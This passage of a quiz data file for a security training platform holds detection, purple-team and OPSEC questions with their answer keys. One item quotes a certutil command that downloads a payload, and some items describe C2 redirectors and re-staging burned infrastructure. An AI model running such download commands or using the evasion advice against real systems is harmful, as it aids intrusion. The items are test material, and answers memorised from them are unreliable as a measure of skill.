    prompt: "Detection rules in the Sigma project are written in which format?",
    answer: {
      type: "mcq",
      accepted: ["YAML"],
      options: ["YAML", "JSON", "XML", "PCAP filters"],
    },
    points: 40,
    difficulty: "easy",
  },
  {
    id: 85,
    category: "Detection & Purple",
    title: "Process Creation Event",
    prompt: "Which Windows Security event ID records the creation of a new process (with command line, if enabled)?",
    answer: { type: "input", accepted: ["4688"] },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 86,
    category: "Detection & Purple",
    title: "certutil as LOLBin",
    prompt:
      "Why is `certutil -urlcache -f http://host/payload payload` a living-off-the-land technique?",
    answer: {
      type: "mcq",
      accepted: [
        "It downloads a file while executing through a signed, trusted Windows binary",
      ],
      options: [
        "It downloads a file while executing through a signed, trusted Windows binary",
        "It encrypts the download channel with TLS",
        "It disables Windows Defender real-time protection",
        "It patches the event log service to hide entries",
      ],
    },
    points: 60,
    difficulty: "medium",
  },
  {
    id: 87,
    category: "Detection & Purple",
    title: "Persistence Tactic",
    prompt: "What is the MITRE ATT&CK tactic ID for Persistence?",
    answer: { type: "input", accepted: ["TA0003"] },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 88,
    category: "Detection & Purple",
    title: "Pattern Matching Rules",
    prompt:
      "Which tool's rules match strings and conditions against binaries and memory dumps — the standard for malware family triage?",
    answer: { type: "input", accepted: ["YARA"] },
    points: 70,
    difficulty: "hard",
  },
  {
    id: 89,
    category: "Detection & Purple",
    title: "Exfiltration Tactic",
    prompt: "What is the MITRE ATT&CK tactic ID for Exfiltration?",
    answer: { type: "input", accepted: ["TA0010"] },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 90,
    category: "Detection & Purple",
    title: "Purple Team Objective",
    prompt: "What is the core objective of a purple team exercise?",
    answer: {
      type: "mcq",
      accepted: [
        "Execute adversary emulation while defenders measure telemetry and tune detections in real time",
      ],
      options: [
        "Execute adversary emulation while defenders measure telemetry and tune detections in real time",
        "Compete so red and blue can score points against each other",
        "Have one operator perform both the pentest and the remediation",
        "Split vulnerability scanning between two auditing vendors",
      ],
    },
    points: 45,
    difficulty: "easy",
  },

  // ---------------- OPSEC & Methodology (91–100) ----------------
  {
    id: 91,
    category: "OPSEC & Methodology",
    title: "Authorization Document",
    prompt:
      "Before the first packet touches an authorized target, which document must name that target and define permitted testing?",
    answer: {
      type: "mcq",
      accepted: ["The signed statement of work / rules of engagement"],
      options: [
        "The signed statement of work / rules of engagement",
        "A verbal agreement with the sysadmin",
        "The client's public security page",
        "The final report template",
      ],
    },
    points: 40,
    difficulty: "easy",
  },
  {
    id: 92,
    category: "OPSEC & Methodology",
    title: "Redirector Purpose",
    prompt:
      "Why does an operator front C2 traffic through a redirector (CDN fronting, reverse proxy)?",
    answer: {
      type: "mcq",
      accepted: [
        "To separate the C2 infrastructure's real address from what the target observes",
      ],
      options: [
        "To separate the C2 infrastructure's real address from what the target observes",
        "To increase available bandwidth for transfers",
        "To bypass all EDR userland hooks",
        "To avoid paying for domain registration",
      ],
    },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 93,
    category: "OPSEC & Methodology",
    title: "DNS Tunnel Signature",
    prompt:
      "From the defender's perspective, the clearest network signature of DNS-tunnel C2 is:",
    answer: {
      type: "mcq",
      accepted: [
        "Unusual volume and entropy of TXT and subdomain queries toward a single zone",
      ],
      options: [
        "Unusual volume and entropy of TXT and subdomain queries toward a single zone",
        "A spike in ARP broadcast traffic",
        "Systematic UDP checksum errors",
        "TCP window-size anomalies on port 53",
      ],
    },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 94,
    category: "OPSEC & Methodology",
    title: "Handling Harvested Credentials",
    prompt:
      "Handling credentials harvested during an authorized engagement, correct methodology is to:",
    answer: {
      type: "mcq",
      accepted: [
        "Store them encrypted in the engagement vault and show only redacted proof in the report",
      ],
      options: [
        "Store them encrypted in the engagement vault and show only redacted proof in the report",
        "Paste them into the project chat channel for quick access",
        "Email them to the client's entire IT department",
        "Keep them in a plaintext file on the testing VM until the debrief",
      ],
    },
    points: 45,
    difficulty: "easy",
  },
  {
    id: 95,
    category: "OPSEC & Methodology",
    title: "Kill Chain Phases",
    prompt: "The classic intelligence-driven Cyber Kill Chain model has how many phases?",
    answer: { type: "input", accepted: ["7"] },
    points: 40,
    difficulty: "easy",
  },
  {
    id: 96,
    category: "OPSEC & Methodology",
    title: "Active Reconnaissance",
    prompt: "Which of these activities is ACTIVE reconnaissance (it touches the target)?",
    answer: {
      type: "mcq",
      accepted: ["A TCP connect scan of the target's web server"],
      options: [
        "Reading the target's public job postings",
        "A TCP connect scan of the target's web server",
        "WHOIS lookups on the target's domain",
        "Reviewing archived copies of the target's website",
      ],
    },
    points: 55,
    difficulty: "medium",
  },
  {
    id: 97,
    category: "OPSEC & Methodology",
    title: "Resource Development Tactic",
    prompt: "What is the MITRE ATT&CK tactic ID for Resource Development?",
    answer: { type: "input", accepted: ["TA0042"] },
    points: 70,
    difficulty: "hard",
  },
  {
    id: 98,
    category: "OPSEC & Methodology",
    title: "Burning Infrastructure",
    prompt:
      "Mid-engagement your C2 domain is blocked and attributed by the blue team. The OPSEC-correct response is to:",
    answer: {
      type: "mcq",
      accepted: [
        "Retire the domain and re-stage new infrastructure — reusing burned assets links campaigns",
      ],
      options: [
        "Retire the domain and re-stage new infrastructure — reusing burned assets links campaigns",
        "Reuse the domain immediately from a different IP address",
        "Stand up a second C2 server on the same domain",
        "Re-register the domain with fresh WHOIS data",
      ],
    },
    points: 60,
    difficulty: "medium",
  },
  {
    id: 99,
    category: "OPSEC & Methodology",
    title: "Deconfliction",
    prompt: "What does deconfliction mean in an authorized engagement?",
    answer: {
      type: "mcq",
      accepted: [
        "Coordinating with the client's SOC so tester activity is not mistaken for a real intrusion (and vice versa)",
      ],
      options: [
        "Coordinating with the client's SOC so tester activity is not mistaken for a real intrusion (and vice versa)",
        "Resolving a contract dispute between two testing vendors",
        "Deduplicating two exploit attempts against one CVE",
        "Merging the red team and blue team reports",
      ],
    },
    points: 75,
    difficulty: "hard",
  },
  {
    id: 100,
    category: "OPSEC & Methodology",
    title: "Action Logging",
    prompt:
      "Operators keep a timestamped log of every action during an engagement primarily because:",
    answer: {
      type: "mcq",
      accepted: [
        "It is evidence of scope compliance and reconstructs the intrusion timeline for the client's defenders",
      ],
      options: [
        "It is evidence of scope compliance and reconstructs the intrusion timeline for the client's defenders",
        "Hourly billing cannot be computed without it",
        "The C2 framework requires a synced journal",
        "Bug bounty platforms reject unlogged submissions",
      ],
    },
    points: 55,
    difficulty: "medium",
  },
];
